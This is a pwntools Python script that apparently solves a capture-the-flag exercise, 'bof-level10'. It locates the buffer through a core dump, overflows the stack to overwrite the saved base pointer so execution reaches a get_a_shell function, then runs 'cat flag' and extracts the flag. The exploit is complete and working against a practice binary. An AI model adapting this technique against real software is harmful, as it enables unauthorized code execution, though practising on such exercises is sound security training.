from pwn import *

DEBUG = False # flag to swap between development mode and final execution

elf = ELF("./bof-level10")

# crash the program!
io = elf.process(env={}, setuid=False) # setuid False is necessary to dump a core file
crashing_payload = cyclic(128)
io.sendline(crashing_payload)
io.wait() # wait for the program to terminal
core = io.corefile
buffer_address = core.stack.find(crashing_payload) # find the payload on the stack in the core dump

if DEBUG:
  context.terminal = ["tmux", "splitw", "-h"]
  context.log_level = "DEBUG"
  io = elf.debug(env={})
else:
  io = elf.process(env={})

# exploit the program!

# First fill the buffer with many copies of get_a_shell().
# Then overwrite the saved base pointer with a pointer
# back into the buffer (buffer_address + 64).
# When the function returns, execution lands inside
# the buffer and eventually hits one of the get_a_shell() addresses.

# target = p32(0x0804852b)
addr_get_a_shell = p32(elf.symbols['get_a_shell'])

payload = addr_get_a_shell * 31
# payload += p32(0xffffd478 + 64)
payload += p32(buffer_address + 64)

io.sendline(payload)

# get the flag
# io.interactive()

sleep(0.5)
io.sendline(b"cat flag")
import re
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
